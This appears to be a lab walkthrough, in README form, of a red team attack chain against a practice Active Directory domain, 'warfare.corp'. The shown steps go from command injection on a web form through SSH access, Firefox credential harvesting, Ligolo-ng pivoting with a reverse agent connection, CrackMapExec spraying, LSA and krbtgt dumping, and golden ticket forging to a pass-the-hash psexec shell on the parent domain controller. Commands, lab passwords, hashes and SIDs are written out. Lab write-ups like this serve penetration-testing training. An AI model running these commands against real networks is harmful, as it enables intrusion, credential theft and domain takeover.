# Red Team Lab Walkthrough

This project demonstrates an end to end red team attack path starting from an external web application and ending in full compromise of the parent domain controller. It includes initial access, privilege escalation, pivoting, internal network enumeration, credential extraction, and Kerberos ticket forgery.

---

## 1. External Recon

<img width="630" height="130" alt="image" src="https://github.com/user-attachments/assets/c4c6db0c-d769-4463-9959-b971ad15d7cb" />

<img width="853" height="482" alt="image" src="https://github.com/user-attachments/assets/6dc09c0e-9f5c-47e4-9add-fdeb7765cfbf" />

A scan revealed that the public facing web server had port 80 open.

Visiting the site showed a login page with a signup option. I created a random user account to test functionality. The signup worked and the new account successfully logged into the dashboard.

<img width="1625" height="775" alt="image" src="https://github.com/user-attachments/assets/b57f19fc-27af-4c27-9c82-5fd755f188e2" />


---

## 2. Discovering Command Execution

While intercepting traffic with Burp, the newsletter email field behaved abnormally. Testing the input revealed command execution on the server.

<img width="1842" height="920" alt="image" src="https://github.com/user-attachments/assets/aaf451c0-373c-4dfb-bfcd-9d6470a9400f" />

From this field, sensitive files were readable:


A user named `privilege` was listed with visible credentials.

---

## 3. SSH Access to Web Server

Using the discovered credentials:
ssh privilege@192.168.80.10


The credentials worked, providing a shell on the web server.

---

## 4. Host Enumeration

Once inside the machine, enumeration revealed:

- The host had two network adapters  
- One adapter connected to the external network  
- The other adapter reached an internal VLAN not accessible from my VPN connection  

I looked for stored credentials. The system had Mozilla Firefox installed, so I checked browser artifacts.

<img width="980" height="813" alt="image" src="https://github.com/user-attachments/assets/15f83d6f-e660-43cc-85f6-b628b86cc734" />

<img width="962" height="535" alt="image" src="https://github.com/user-attachments/assets/0bf36257-a841-4d60-a73b-b898aaf992a1" />


ls -la .mozilla/
cd .mozilla/firefox/
cd b2rri1qd.default-release
sqlite3 places.sqlite
.tables
select * from moz_bookmarks;

<img width="687" height="300" alt="image" src="https://github.com/user-attachments/assets/3ed283bd-01b6-48f9-bc27-6a0c652a0d58" />


Inside Firefox bookmarks I found additional internal credentials that would later be used for lateral movement.

---

## 5. Pivoting into the Internal Network with Ligolo-ng

The internal network `192.168.98.0/24` was unreachable directly, so I used Ligolo-ng for pivoting.

### Download Ligolo-ng (attacker machine)

wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz

wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz


### Configure TUN interface

<img width="599" height="325" alt="image" src="https://github.com/user-attachments/assets/671a60b3-8aa5-4368-9c22-f578b4f437b5" />

sudo ip tuntap add user <your_user> mode tun ligolo
sudo ip route del 192.168.98.0/24 dev tun0
sudo ip link set ligolo up
sudo ip route add 192.168.98.0/24 dev ligolo



### Start the Ligolo proxy
./proxy -selfcert -laddr 0.0.0.0:443


### Run the agent on the compromised server

./agent -connect <attacker-ip>:443 -ignore-cert

Start the session and tunnel:
session
start

<img width="623" height="335" alt="image" src="https://github.com/user-attachments/assets/d749ea00-42fc-4b1a-8efa-95993064c6ef" />


The internal network is now reachable.

---

## 6. Internal Discovery

Ping sweep:

nmap -sn 192.168.98.0/24
Live hosts:

192.168.98.2
192.168.98.15
192.168.98.30
192.168.98.120

<img width="689" height="299" alt="image" src="https://github.com/user-attachments/assets/360fa361-c92b-45f3-9cde-58ffe6b4ef31" />

Saved them to `target.txt`.

---

## 7. Credential Spraying with CrackMapExec

Using credentials found earlier:

crackmapexec --verbose smb target.txt -u john -p User1@#$%6

<img width="879" height="127" alt="image" src="https://github.com/user-attachments/assets/67434a31-e8a2-42d3-b002-4e86c7e75a3d" />

Result:

- User `john` was a local administrator on `192.168.98.30` (MGMT)

---

## 8. Dumping LSA Secrets

Dump secrets from the MGMT machine:


crackmapexec --verbose smb 192.168.98.30 -u john -p User1@#$%6 --lsa

crackmapexec --verbose smb 192.168.98.30 -u john -p User1@#$%6 --lsa

<img width="786" height="195" alt="image" src="https://github.com/user-attachments/assets/b7e003b9-df9b-4e39-a534-560277c2cd37" />


This revealed clear text credentials for the user `corpmngr`.

Sprayed them across the subnet:



crackmapexec --verbose smb target.txt -u corpmngr -p 'User4&&'

<img width="844" height="93" alt="image" src="https://github.com/user-attachments/assets/36ce20f6-2914-4eb2-ae0c-a5735f6f5297" />

Result:

- The credentials worked on `192.168.98.120`, the Child Domain Controller (CDC)

Updated hosts file:



192.168.98.2 warfare.corp dc01.warfare.corp
192.168.98.120 child.warfare.corp cdc.child.warfare.corp


---

## 9. Extracting the Child Domain krbtgt Hash



secretsdump.py -debug child/corpmngr:'User4&&'@cdc.child.warfare.corp -just-dc-user 'child\krbtgt'

<img width="749" height="286" alt="image" src="https://github.com/user-attachments/assets/3e7486c1-1a92-472f-ba8a-bf63dc601a2b" />

Recovered:

- KRBTGT AES256 hash  
- Parent domain SID  
- Child domain SID  

---

## 10. SID Enumeration



lookupsid.py child/corpmngr:'User4&&'@child.warfare.corp

<img width="686" height="120" alt="image" src="https://github.com/user-attachments/assets/7cafd8b2-8310-4dda-9680-69f84a3b012e" />

lookupsid.py child/corpmngr:'User4&&'@warfare.corp


Values obtained:

- KRBTGT AES256 hash:  
  `ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2`
- Parent SID:  
  `S-1-5-21-3375883379-808943238-3239386119`
- Child SID:  
  `S-1-5-21-3754860944-83624914-1883974761`

---

## 11. Forging a Golden Ticket

Using the recovered KRBTGT hash:



ticketer.py -domain child.warfare.corp -aesKey ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2 -domain-sid S-1-5-21-3754860944-83624914-1883974761 -groups 516 -user-id 1106 -extra-sid S-1-5-21-3375883379-808943238-3239386119-516,S-1-5-9 'corpmngr'

<img width="657" height="324" alt="image" src="https://github.com/user-attachments/assets/22543c34-83ca-4673-aa97-e1d64505e952" />

Set the ticket:



export KRB5CCNAME=corpmngr.ccache


Request a service ticket:



getST.py -spn 'CIFS/dc01.warfare.corp' -k -no-pass child.warfare.corp/corpmngr


Set final ccache:



export KRB5CCNAME=corpmngr@CIFS_dc01.warfare.corp
@WARFARE.CORP.ccache


---

## 12. Compromising the Parent Domain Controller

Dump the Administrator password:



secretsdump.py -k -no-pass dc01.warfare.corp -just-dc-user 'warfare\Administrator'

<img width="769" height="387" alt="image" src="https://github.com/user-attachments/assets/d989556a-5df3-4372-8685-774cd917c55b" />

Use PsExec to obtain full system shell:



psexec.py -debug 'warfare/Administrator@dc01.warfare.corp' -hashes aad3b435b51404eeaad3b435b51404ee:a2f7b77b62cd97161e18be2ffcfdfd60

<img width="846" height="227" alt="image" src="https://github.com/user-attachments/assets/1cbc2017-dfe9-4942-b6be-7fe1840a928e" />

Result: Full compromise of the parent domain.

---

## Summary

This lab demonstrated a complete red team attack chain:

- Web application exploit leading to RCE  
- SSH access to a perimeter host  
- Discovery of multi homed network paths  
- Pivoting into isolated internal networks with Ligolo-ng  
- Credential spraying and privilege escalation  
- Child domain compromise  
- Forging Golden Tickets  
- Full compromise of the root domain controller  

This workflow simulates realistic adversary behavior in a corporate environment.


